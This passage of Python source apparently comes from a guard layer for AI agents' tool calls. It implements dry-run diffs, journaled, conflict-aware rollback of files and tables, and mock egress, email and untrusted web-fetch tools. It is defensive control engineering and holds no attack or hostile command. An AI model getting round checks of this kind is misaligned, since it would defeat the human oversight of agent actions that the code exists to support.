        self.guard._active_tx = None
        self.guard._last_tx = self
        if exc_type is None:
            self.committed = True
        return False  # never swallow Blocked

    def call(self, name: str, **args: Any) -> Any:
        tool = self.guard.tools[name]
        if self.dry_run and (tool.mutating or tool.irreversible):
            diff = self.guard.preview(name, **args)
            self.planned.append((name, dict(args), diff))
            return {"dry_run": True, "tool": name, "diff": diff}
        return self.guard.call(name, **args)

    def diff(self) -> str:
        """Combined dry-run diff of everything planned in this tx."""
        return "\n".join(d for _, _, d in self.planned)

    # ------------------------------------------------ conflict tracking

    def _note_concurrent(self) -> None:
        """Record concurrent changes to resources this transaction did
        not journal, then move the baseline to current state. Journaled
        resources are judged exactly at rollback time instead."""
        files, tables = self.guard._manifests()
        for rel in sorted(set(files) | set(self._baseline_files)):
            if rel in self._file_snapshots:
                continue
            if files.get(rel) != self._baseline_files.get(rel):
                entry = (
                    f"file {rel} (concurrent change preserved; "
                    "not touched by transaction)"
                )
                if entry not in self._concurrent:
                    self._concurrent.append(entry)
        for table in sorted(set(tables) | set(self._baseline_tables)):
            if table in self._table_snapshots:
                continue
            if tables.get(table) != self._baseline_tables.get(table):
                entry = (
                    f"table {table} (concurrent change preserved; "
                    "not touched by transaction)"
                )
                if entry not in self._concurrent:
                    self._concurrent.append(entry)
        self._baseline_files, self._baseline_tables = files, tables

    def _capture_after_images(self) -> None:
        guard = self.guard
        for rel in self._touched_files:
            try:
                path = guard._lexical(rel)
            except Blocked:
                self._file_after[rel] = _NON_FILE
                continue
            if guard.file_journal is not None:
                self._file_after[rel] = guard.file_journal.snapshot(path)
            elif path.is_symlink():
                self._file_after[rel] = ("symlink", os.readlink(path))
            elif path.is_dir():
                self._file_after[rel] = ("dir", _posix_mode(path))
            elif special_type(path) is not None:
                self._file_after[rel] = (
                    "special", special_type(path),
                    stat.S_IMODE(path.lstat().st_mode)
                    if os.name == "posix" else None)
            elif path.is_file():
                self._file_after[rel] = _file_state(path)
            elif path.exists():
                self._file_after[rel] = _NON_FILE
            else:
                self._file_after[rel] = None
        for table in self._touched_tables:
            self._table_after[table] = guard.db.get_table(table)
            get_sequence = getattr(guard.db, "get_sequence", None)
            if get_sequence is not None:
                self._table_sequence_after[table] = get_sequence(table)
        self._touched_files.clear()
        self._touched_tables.clear()
        # This call's own changes join the baseline; anything that
        # changes after this point is concurrent by definition.
        self._baseline_files, self._baseline_tables = guard._manifests()

    # ------------------------------------------------ rollback

    def rollback(self, force: bool = False) -> RollbackReport:
        """Restore prior state without clobbering concurrent edits.

        An item whose current state differs from the agent's
        after-image is skipped and reported in report.conflicts, so
        hash_match stays False and says why. force=True overwrites
        journaled conflicts anyway; it is an explicit human decision,
        and the conflicts are still reported. Concurrent changes to
        resources the transaction never touched are always preserved.
        """
        restored: list[str] = []
        conflicts: list[str] = []
        guard = self.guard
        self._note_concurrent()
        conflicts.extend(self._concurrent)
        for rel, prior in reversed(list(self._file_snapshots.items())):
            self._rollback_file(rel, prior, force, restored, conflicts)
        for table, prior in reversed(list(self._table_snapshots.items())):
            self._rollback_table(table, prior, force, restored, conflicts)
        for name, restore in reversed(self._restores):
            # Opaque compensating actions cannot be conflict-checked;
            # that limit is documented rather than papered over.
            restore()
            restored.append(f"compensating action for {name}")
        report = RollbackReport(
            restored=restored,
            non_rollbackable=list(self._non_rollbackable),
            hash_before=self.hash_before,
            hash_after=guard.state_hash(),
            conflicts=conflicts,
        )
        self._file_snapshots.clear()
        self._file_modes.clear()
        self._file_owners.clear()
        self._file_flags.clear()
        self._file_link_ids.clear()
        self._file_meta.clear()
        self._table_snapshots.clear()
        self._table_sequences.clear()
        self._file_after.clear()
        self._table_after.clear()
        self._table_sequence_after.clear()
        self._restores.clear()
        self._concurrent.clear()
        return report

    def _rollback_file(
        self,
        rel: str,
        prior: Optional[bytes],
        force: bool,
        restored: list[str],
        conflicts: list[str],
    ) -> None:
        guard = self.guard
        try:
            path = guard._lexical(rel)
        except Blocked:
            conflicts.append(
                f"file {rel} (path now escapes the workspace root; "
                "left untouched)"
            )
            return
        if isinstance(prior, GitSnapshot) or prior is _NON_FILE:
            self._rollback_file_git(rel, prior, force, restored, conflicts, path)
            return
        if path.is_symlink():
            current: Any = ("symlink", os.readlink(path))
        elif path.is_dir():
            current = ("dir", _posix_mode(path))
        elif special_type(path) is not None:
            current = ("special", special_type(path),
                       stat.S_IMODE(path.lstat().st_mode)
                       if os.name == "posix" else None)
        elif path.is_file():
            current = _file_state(path)
        elif path.exists():
            current = _NON_FILE
        else:
            current = None
        after = self._file_after.get(rel, current)
        prior_mode = self._file_modes.get(rel)
        prior_owner = self._file_owners.get(rel)
        owner_at_prior = (prior is None or prior_owner is None
                          or owner_state(path) == prior_owner)
        prior_flags = self._file_flags.get(rel)
        flags_at_prior = (prior is None or prior_flags is None
                          or flags_state(path) == prior_flags)
        current_mode = _posix_mode(path)
        prior_meta = self._file_meta.get(rel)
        if prior_meta is None or prior is None:
            meta_at_prior = True
        elif isinstance(prior, tuple) and prior[0] == "symlink":
            meta_at_prior = (path.is_symlink()
                             and (prior_meta[0] is None
                                  or prior_meta[0]
                                  == path.lstat().st_mtime_ns))
        elif isinstance(prior, tuple) and prior[0] == "dir":
            meta_at_prior = (path.is_dir() and not path.is_symlink()
                             and prior_meta[2] == xattr_state(path)[1])
        elif isinstance(prior, tuple) and prior[0] == "oversize":
            meta_at_prior = (
                path.is_file() and not path.is_symlink()
                and prior_meta[0] == path.stat().st_mtime_ns
                and prior_meta[2] == xattr_state(path)[1])
        elif isinstance(prior, tuple):  # special
            meta_at_prior = (
                special_type(path) == prior[1]
                and prior_meta[0] == path.lstat().st_mtime_ns
                and prior_meta[2] == xattr_state(path)[1])
        else:
            meta_at_prior = (
                path.is_file() and not path.is_symlink()
                and prior_meta[0] == path.stat().st_mtime_ns
                and prior_meta[2] == xattr_state(path)[1])
        if current == prior and current_mode == prior_mode \
                and meta_at_prior and owner_at_prior \
                and flags_at_prior:
            restored.append(f"file {rel} (already at prior state)")
            return
        if current == prior and prior is not None:
            # Bytes/kind already back at prior state (a human
            # restored them, or the agent rewrote identical
            # bytes): only mode/mtime/xattrs remain, and
            # metadata-only divergence never conflicts in a
            # Guard transaction. Restore meta, claim prior state.
            try:
                if isinstance(prior, tuple) and prior[0] == "symlink":
                    restore_owner(path, prior_owner)
                    if prior_meta is not None:
                        restore_meta(path, prior_meta[0], None,
                                     follow_symlinks=False)
                else:
                    clear_blocking_flags(path, prior_flags)
                    restore_owner(path, prior_owner)
                    if prior_mode is not None and os.name == "posix" \
                            and not path.is_symlink():
                        path.chmod(prior_mode)
                    if prior_meta is not None:
                        restore_meta(
                            path,
                            None if isinstance(prior, tuple)
                            and prior[0] == "dir" else prior_meta[0],
                            prior_meta[1])
                    restore_flags(path, prior_flags)
            except OSError:
                conflicts.append(
                    f"file {rel} (metadata restore failed; "
                    "left untouched)")
                return
            if prior_meta is not None and prior_meta[3] \
                    and not path.is_symlink() \
                    and xattr_state(path)[1] != prior_meta[2]:
                conflicts.append(
                    f"file {rel} (xattrs over the stored cap "
                    "were not restored; values not journaled)")
                return
            restored.append(f"file {rel} (already at prior state)")
            return
        if isinstance(current, tuple) and current[0] == "special" \
                and not (isinstance(after, tuple)
                         and after[0] == "special"):
            # A special file the agent did not create (its
            # after-image was something else) is never removed to
            # restore prior state, not even under force. One the
            # agent planted is ordinary journaled state.
            conflicts.append(
                f"file {rel} (replaced by a {current[1]}; "
                "left untouched)"
            )
            return
        # Bytes decide conflict; mode alone never does. An agent
        # chmod after its last write is not in the after-image, and
        # undoing it is the point; a human chmod-only change in the
        # same window is overwritten (documented in README), while
        # human bytes are always preserved.
        # A directory's mode alone never conflicts either, same rule
        # as file bytes vs mode above.
        diverged = current != after and not (
            isinstance(current, tuple) and isinstance(after, tuple)
            and current[0] == after[0] in ("dir", "special")
            and (current[0] == "dir" or current[1] == after[1]))
        if diverged and not force:
            conflicts.append(
                f"file {rel} (concurrent edit preserved; rollback skipped)"
            )
            return
        if diverged:
            conflicts.append(
                f"file {rel} (concurrent edit overwritten by force=True)"
            )
        if not (isinstance(prior, tuple) and prior[0] == "oversize"):
            try:
                clear_blocking_flags(
                    path,
                    prior_flags if isinstance(prior, bytes)
                    or (isinstance(prior, tuple)
                        and prior[0] == "dir") else 0)
            except OSError:
                conflicts.append(
                    f"file {rel} (inode flags cannot be cleared by "
                    "this process; left untouched)")
                return
        # Hardlink identity: a deleted or replaced multiply-linked
        # file relinks to a surviving sibling in the workspace
        # instead of returning as a copy that breaks the link.
        prior_link = self._file_link_ids.get(rel)
        if (isinstance(prior, bytes)
                or (isinstance(prior, tuple)
                    and prior[0] == "oversize")) \
                and prior_link and not force:
            current_link = (link_id(path.stat())
                            if path.is_file() and not path.is_symlink()
                            else None)
            if current_link != prior_link:
                sibling = self._hardlink_sibling(
                    rel, prior_link,
                    prior if isinstance(prior, bytes) else None,
                    prior[2] if isinstance(prior, tuple) else None)
                if sibling is None:
                    conflicts.append(
                        f"file {rel} (hardlinked file deleted or "
                        "replaced and no sibling link survives in "
                        "the workspace; restoring a copy would break "
                        "the link, rollback skipped)")
                    return
                try:
                    if path.is_symlink() or path.is_file() \
                            or special_type(path) is not None:
                        path.unlink()
                    elif path.is_dir():
                        path.rmdir()
                    path.parent.mkdir(parents=True, exist_ok=True)
                    os.link(sibling, path)
                    restore_flags(path, prior_flags)
                except OSError:
                    conflicts.append(
                        f"file {rel} (hardlink relink failed; "
                        "left untouched)")
                    return
                restored.append(f"file {rel} (prior hardlink restored)")
                return
        try:
            if prior is None:
                if path.is_symlink() or path.is_file() \
                        or special_type(path) is not None:
                    path.unlink()
                elif path.is_dir():
                    # Only an empty directory goes: contents a human
                    # added inside are preserved as a conflict.
                    path.rmdir()
                restored.append(f"file {rel} (created file removed)")
            elif isinstance(prior, tuple) and prior[0] == "dir":
                if not path.is_dir() or path.is_symlink():
                    if path.is_symlink() or path.is_file():
                        path.unlink()
                    path.parent.mkdir(parents=True, exist_ok=True)
                    path.mkdir()
                restore_owner(path, prior_owner)
                if prior[1] is not None and os.name == "posix":
                    path.chmod(prior[1])
                if prior_meta is not None:
                    restore_meta(path, None, prior_meta[1])
                restore_flags(path, prior_flags)
                restored.append(f"file {rel} (prior directory restored)")
            elif isinstance(prior, tuple) and prior[0] == "special":
                if prior[1] != "fifo":
                    conflicts.append(
                        f"file {rel} (was a {prior[1]}; special "
                        "files other than FIFOs cannot be recreated, "
                        "left untouched)")
                    return
                if special_type(path) != "fifo":
                    if path.is_symlink() or path.is_file() \
                            or special_type(path) is not None:
                        path.unlink()
                    elif path.is_dir():
                        path.rmdir()
                    path.parent.mkdir(parents=True, exist_ok=True)
                    os.mkfifo(path)
                restore_owner(path, prior_owner)
                if prior[2] is not None and os.name == "posix":
                    path.chmod(prior[2])
                if prior_meta is not None:
                    restore_meta(path, prior_meta[0], prior_meta[1])
                restored.append(f"file {rel} (prior FIFO restored)")
            elif isinstance(prior, tuple) and prior[0] == "oversize":
                conflicts.append(
                    f"file {rel} (prior file {prior[1]} bytes, over "
                    f"the memory-backend snapshot cap of "
                    f"{MEMORY_SNAPSHOT_MAX_BYTES} bytes; bytes not "
                    "journaled, rollback skipped; use the git "
                    "journal backend for large files)")
                return
            elif isinstance(prior, tuple):  # ("symlink", target)
                path.parent.mkdir(parents=True, exist_ok=True)
                if path.is_symlink() or path.is_file() \
                        or special_type(path) is not None:
                    path.unlink()
                elif path.is_dir():
                    path.rmdir()
                path.symlink_to(prior[1])
                restore_owner(path, prior_owner)
                if prior_meta is not None:
                    restore_meta(path, prior_meta[0], None,
                                 follow_symlinks=False)
                restored.append(f"file {rel} (prior symlink restored)")
            else:
                path.parent.mkdir(parents=True, exist_ok=True)
                if path.is_symlink() or special_type(path) is not None:
                    # Never write prior bytes through a link the agent
                    # planted where a regular file used to be.
                    path.unlink()
                elif path.is_dir():
                    path.rmdir()  # empty only; contents conflict
                path.write_bytes(prior)
                restore_owner(path, prior_owner)
                if prior_mode is not None and os.name == "posix":
                    path.chmod(prior_mode)
                if prior_meta is not None:
                    restore_meta(path, prior_meta[0], prior_meta[1])
                restore_flags(path, prior_flags)
                restored.append(f"file {rel} (prior bytes restored)")
        except OSError:
            conflicts.append(
                f"file {rel} (directory not empty or not removable; "
                "left untouched)")
            return
        if prior_meta is not None and prior_meta[3] \
                and prior is not None and os.path.lexists(path) \
                and not path.is_symlink() \
                and xattr_state(path)[1] != prior_meta[2]:
            # Bytes/mode/mtime restored, but oversize xattrs
            # were detected, not stored: name it, never clean.
            if restored and restored[-1].startswith(f"file {rel} ("):
                restored.pop()
            conflicts.append(
                f"file {rel} (xattrs over the stored cap were "
                "not restored; values not journaled)")

    def _hardlink_sibling(self, rel: str, prior_link: str,
                          prior_bytes: Optional[bytes],
                          prior_hash: Optional[str] = None
                          ) -> Optional[Path]:
        for candidate in self.guard._workspace_files():
            if candidate.relative_to(self.guard.root).as_posix() == rel:
                continue
            if candidate.is_file() and not candidate.is_symlink() \
                    and inode_id(candidate.stat()) == prior_link \
                    and (prior_bytes is None
                         or read_capped(
                             candidate,
                             MEMORY_SNAPSHOT_MAX_BYTES) == prior_bytes) \
                    and (prior_hash is None
                         or hash_file(candidate) == prior_hash):
                return candidate
        return None

    def _rollback_file_git(
        self,
        rel: str,
        prior: Any,
        force: bool,
        restored: list[str],
        conflicts: list[str],
        path: Path,
    ) -> None:
        """Git-backend twin of _rollback_file: same conflict rules,
        state compared by blob id instead of in-memory bytes."""
        journal = self.guard.file_journal
        assert journal is not None
        if prior is _NON_FILE:
            conflicts.append(
                f"file {rel} (was a non-file before the transaction; "
                "left untouched)"
            )
            return
        if journal.matches(path, prior):
            restored.append(f"file {rel} (already at prior state)")
            return
        if journal.matches(path, prior, include_mode=False) \
                and prior.oid is not None or (
                    journal.matches(path, prior, include_mode=False)
                    and (prior.directory or prior.special is not None
                         or prior.symlink is not None)):
            # Bytes/kind at prior, meta diverged: metadata-only
            # divergence never conflicts in Guard; restore meta.
            try:
                journal.restore(path, prior)
            except OSError:
                conflicts.append(
                    f"file {rel} (metadata restore failed; "
                    "left untouched)")
                return
            if prior.xattrs_oversize and not path.is_symlink() \
                    and xattr_state(path)[1] != prior.xattrs_digest:
                conflicts.append(
                    f"file {rel} (xattrs over the stored cap "
                    "were not restored; values not journaled)")
                return
            restored.append(f"file {rel} (already at prior state)")
            return
        after = self._file_after.get(rel)
        if special_type(path) is not None and not (
                isinstance(after, GitSnapshot)
                and after.special is not None):
            conflicts.append(
                f"file {rel} (replaced by a {special_type(path)}; "
                "left untouched)"
            )
            return
        if prior.special is not None and prior.special != "fifo":
            conflicts.append(
                f"file {rel} (was a {prior.special}; special files "
                "other than FIFOs cannot be recreated, left untouched)"
            )
            return
        diverged = after is _NON_FILE or (
            isinstance(after, GitSnapshot)
            and not journal.matches(path, after, include_mode=False)
        )
        if diverged:
            if not force:
                conflicts.append(
                    f"file {rel} (concurrent edit preserved; rollback skipped)"
                )
                return
            conflicts.append(
                f"file {rel} (concurrent edit overwritten by force=True)"
            )
        if prior.link_id and not force:
            current_link = (link_id(path.stat())
                            if path.is_file() and not path.is_symlink()
                            else None)
            if current_link != prior.link_id:
                sibling = self._hardlink_sibling(
                    rel, prior.link_id, None,
                    journal.sha256_of(prior))
                if sibling is None:
                    conflicts.append(
                        f"file {rel} (hardlinked file deleted or "
                        "replaced and no sibling link survives in "
                        "the workspace; restoring a copy would break "
                        "the link, rollback skipped)")
                    return
                try:
                    clear_blocking_flags(path, prior.flags)
                    if path.is_symlink() or path.is_file() \
                            or special_type(path) is not None:
                        path.unlink()
                    elif path.is_dir():
                        path.rmdir()
                    path.parent.mkdir(parents=True, exist_ok=True)
                    os.link(sibling, path)
                    restore_flags(path, prior.flags)
                except OSError:
                    conflicts.append(
                        f"file {rel} (hardlink relink failed; "
                        "left untouched)")
                    return
                restored.append(f"file {rel} (prior hardlink restored)")
                return
        try:
            journal.restore(path, prior)
        except OSError:
            conflicts.append(
                f"file {rel} (directory not empty or not removable; "
                "left untouched)")
            return
        if prior.xattrs_oversize and os.path.lexists(path) \
                and not path.is_symlink() \
                and xattr_state(path)[1] != prior.xattrs_digest:
            conflicts.append(
                f"file {rel} (xattrs over the stored cap were "
                "not restored; values not journaled)")
            return
        if prior.directory:
            restored.append(f"file {rel} (prior directory restored)")
        elif prior.special is not None:
            restored.append(f"file {rel} (prior FIFO restored)")
        elif prior.symlink is not None:
            restored.append(f"file {rel} (prior symlink restored)")
        elif prior.oid is None:
            restored.append(f"file {rel} (created file removed)")
        else:
            restored.append(f"file {rel} (prior bytes restored)")

    def _restore_sequence(
        self,
        table: str,
        force: bool,
        conflicts: list[str],
        sequence_current: Optional[list],
    ) -> None:
        # Rewind the id counter the agent consumed, after the rows
        # are back (reinserting explicit ids moves it again). A
        # counter someone else moved after the agent's after-image
        # is a concurrent edit: preserve it and name it, exactly
        # like a concurrent row. force=True overwrites it too.
        if table not in self._table_sequences or sequence_current is None:
            return
        prior = self._table_sequences[table]
        after = self._table_sequence_after.get(table, sequence_current)
        if not force and sequence_current != after:
            conflicts.append(
                f"table {table} sequence (concurrent change "
                "preserved; rollback skipped sequence)"
            )
            return
        set_sequence = getattr(self.guard.db, "set_sequence", None)
        if set_sequence is not None:
            set_sequence(table, prior)

    def _rollback_table(
        self,
        table: str,
        prior: Optional[list],
        force: bool,
        restored: list[str],
        conflicts: list[str],
    ) -> None:
        guard = self.guard
        current = guard.db.get_table(table)
        after = self._table_after.get(table, current)
        get_sequence = getattr(guard.db, "get_sequence", None)
        sequence_current = (
            get_sequence(table) if get_sequence is not None else None
        )
        if _rows_equal(current, prior):
            # The parent rows can be back at prior state (the agent
            # re-inserted what it deleted) while a foreign-key cascade
            # from the delete still has child rows missing. Restoring
            # the table is a row no-op that lets the adapter undo the
            # cascade.
            has_cascade = getattr(guard.db, "has_cascade_undo", None)
            if prior is not None and has_cascade is not None and has_cascade(table):
                guard.db.set_table(table, prior)
                restored.append(
                    f"table {table} (already at prior state; "
                    "cascaded child rows restored)"
                )
            else:
                restored.append(f"table {table} (already at prior state)")
            if prior is not None:
                self._restore_sequence(
                    table, force, conflicts, sequence_current
                )
            return
        if current is None and after is not None and not force:
            # Someone dropped the table after the agent touched it.
            # That is a concurrent edit like any other: preserve it,
            # report it, and never resurrect an empty table.
            conflicts.append(
                f"table {table} (dropped concurrently; left dropped, "
                "rollback skipped)"
            )
            return
        if force or _rows_equal(current, after):
            if not _rows_equal(current, after):
                conflicts.append(
                    f"table {table} (concurrent edit overwritten by force=True)"
                )
            if prior is None:
                guard.db.drop_table(table)
                restored.append(f"table {table} (created table removed)")
            else:
                guard.db.set_table(table, prior)
                restored.append(f"table {table} ({len(prior)} row(s) restored)")
                self._restore_sequence(
                    table, force, conflicts, sequence_current
                )
            return
        # Row-level merge: undo the agent's row changes, preserve
        # concurrent rows. A concurrent edit to a row the agent added
        # or removed (same id, different content) wins over rollback.
        prior_rows = prior or []
        after_rows = after or []
        working = copy.deepcopy(current or [])
        for row in _multiset_diff(after_rows, prior_rows):
            if _remove_exact_row(working, row):
                pass
            elif _same_id_row(working, row) is not None:
                conflicts.append(
                    f"table {table} row id={row.get('id')} "
                    "(concurrent edit preserved; rollback skipped that row)"
                )
            # else: a concurrent edit already removed the agent's row,
            # which is the state rollback wanted anyway.
        for row in _multiset_diff(prior_rows, after_rows):
            if any(_row_key(candidate) == _row_key(row) for candidate in working):
                continue
            if _same_id_row(working, row) is not None:
                conflicts.append(
                    f"table {table} row id={row.get('id')} "
                    "(concurrent edit preserved; rollback skipped that row)"
                )
            else:
                working.append(copy.deepcopy(row))
        if prior is None and not working:
            guard.db.drop_table(table)
            restored.append(f"table {table} (created table removed)")
        else:
            guard.db.set_table(table, working)
            restored.append(
                f"table {table} (agent row changes undone, "
                "concurrent rows preserved)"
            )
            if prior is not None:
                self._restore_sequence(
                    table, force, conflicts, sequence_current
                )
        # Any residual divergence from prior state is preserved
        # concurrent work; name it so hash_match=False is explained.
        residual = working if not (prior is None and not working) else None
        if not _rows_equal(residual, prior) and not any(
            c.startswith(f"table {table} ") for c in conflicts
        ):
            conflicts.append(
                f"table {table} (concurrent change preserved; "
                "table differs from prior state)"
            )


# ---------------------------------------------------------------- builtins


def register_builtins(guard: Guard, untrusted_content: str = "") -> Guard:
    """Register filesystem / shell / mock DB / mock egress tools.

    HTTP and email are mocks: they record into guard.egress_log /
    guard.sent_mail and never touch the network. Swap in real tools
    with the same flags (egress=True, irreversible=True) to enforce
    the same policy on a live stack.
    """
    root = guard.root

    def fs_read(path: str) -> str:
        if special_type(guard._lexical(path)) is not None:
            raise Blocked("fs", ["special_file"],
                          f"{path!r} is a special file; refusing to "
                          "open it (a FIFO read would block)")
        return guard._resolve(path).read_text(encoding="utf-8", errors="replace")

    def fs_write(path: str, content: str) -> str:
        if special_type(guard._lexical(path)) is not None:
            raise Blocked("fs", ["special_file"],
                          f"{path!r} is a special file; refusing to "
                          "open it (a FIFO write would block)")
        guard._snapshot_file(path)
        p = guard._resolve(path)
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
        return f"wrote {path} ({len(content)} chars)"

    def fs_write_diff(args: dict) -> str:
        path, content = str(args["path"]), str(args["content"])
        p = guard._resolve(path)
        if p.is_file() and p.stat().st_size > MEMORY_SNAPSHOT_MAX_BYTES:
            return (f"~ modify {path} ({p.stat().st_size} bytes; "
                    "diff omitted for large file)")
        before = p.read_text(encoding="utf-8", errors="replace") if p.is_file() else ""
        diff = difflib.unified_diff(
            before.splitlines(keepends=True),
            content.splitlines(keepends=True),
            fromfile=f"a/{path}",
            tofile=f"b/{path}",
        )
        return "".join(diff) or f"(no change to {path})"

    def fs_delete(path: str) -> str:
        # Deleting a symlink deletes the link, not its target.
        guard._snapshot_file(path, through_link=False)
        guard._lexical(path).unlink()
        return f"deleted {path}"

    def fs_delete_diff(args: dict) -> str:
        path = str(args["path"])
        p = guard._lexical(path)
        if p.is_symlink():
            return f"- delete symlink {path} -> {os.readlink(p)}"
        if special_type(p) is not None:
            return f"- delete {special_type(p)} {path}"
        n = p.stat().st_size if p.is_file() else 0
        return f"- delete file {path} ({n} bytes)"

    def shell(command: str) -> str:
        proc = subprocess.run(
            command,
            shell=True,
            cwd=str(root),
            capture_output=True,
            text=True,
            timeout=10,
        )
        return (proc.stdout + proc.stderr).strip()

    def db_query(table: str) -> list:
        return guard.db.get_table(table) or []

    def db_insert(table: str, row: dict) -> str:
        guard._snapshot_table(table)
        guard.db.insert_row(table, row)
        return f"inserted into {table}"

    def db_insert_diff(args: dict) -> str:
        return f"+ insert into {args['table']}: {json.dumps(args['row'], default=str)}"

    def db_delete_rows(table: str, where_key: str = None, where_value: Any = None) -> str:
        guard._snapshot_table(table)
        n = guard.db.delete_rows(table, where_key, where_value)
        if where_key is None:
            return f"deleted all {n} rows from {table}"
        return f"deleted {n} rows from {table}"

    def db_delete_diff(args: dict) -> str:
        table = str(args["table"])
        rows = guard.db.get_table(table) or []
        key, value = args.get("where_key"), args.get("where_value")
        doomed = rows if key is None else [r for r in rows if r.get(key) == value]
        sample = ", ".join(str(r.get("id", "?")) for r in doomed[:5])
        return (
            f"- delete {len(doomed)} of {len(rows)} rows from {table}"
            + (f" (ids: {sample}{'...' if len(doomed) > 5 else ''})" if doomed else "")
        )

    def db_drop_table(table: str) -> str:
        guard._snapshot_table(table)
        n = guard.db.drop_table(table)
        return f"dropped table {table} ({n} rows)"

    def db_drop_diff(args: dict) -> str:
        table = str(args["table"])
        n = len(guard.db.get_table(table) or [])
        return f"- DROP TABLE {table} ({n} rows would be destroyed)"

    def http_post(url: str, body: str) -> dict:
        guard.egress_log.append({"url": url, "body": body})
        return {"status": 200, "mock": True}

    def web_fetch(url: str) -> str:
        return untrusted_content or f"[mock fetched content from {url}]"

    def send_email(to: str, subject: str, body: str) -> dict:
        guard.sent_mail.append({"to": to, "subject": subject, "body": body})
        return {"sent": True, "mock": True}

    def email_diff(args: dict) -> str:
        return (
            f"send email to {args['to']}: {args['subject']!r} "
            f"({len(str(args['body']))} chars) [irreversible once sent]"
        )

    guard.register(Tool("fs_read", "Read a file from the workspace.", fs_read))
    guard.register(
        Tool("fs_write", "Write a file in the workspace.", fs_write,
             mutating=True, diff=fs_write_diff, journaled=True)
    )
    guard.register(
        Tool("fs_delete", "Delete a file in the workspace.", fs_delete,
             mutating=True, diff=fs_delete_diff, journaled=True)
    )
    guard.register(
        Tool("shell", "Run a shell command in the workspace.", shell, mutating=True)
    )
    guard.register(
        Tool("db_query", "Read rows from a database table.", db_query, private=True)
    )
    guard.register(
        Tool("db_insert", "Insert a row into a database table.", db_insert,
             mutating=True, diff=db_insert_diff, journaled=True)
    )
    guard.register(
        Tool("db_delete_rows", "Delete matching rows from a table.", db_delete_rows,
             mutating=True, diff=db_delete_diff, journaled=True)
    )
    guard.register(
        Tool("db_drop_table", "Drop a database table.", db_drop_table,
             mutating=True, diff=db_drop_diff, journaled=True)
    )
    guard.register(
        Tool("http_post", "POST data to an external URL.", http_post, egress=True)
    )
    guard.register(
        Tool("web_fetch", "Fetch a web page.", web_fetch, untrusted=True)
    )
    guard.register(
        Tool("send_email", "Send an email.", send_email,
             egress=True, irreversible=True, diff=email_diff)
    )
    return guard
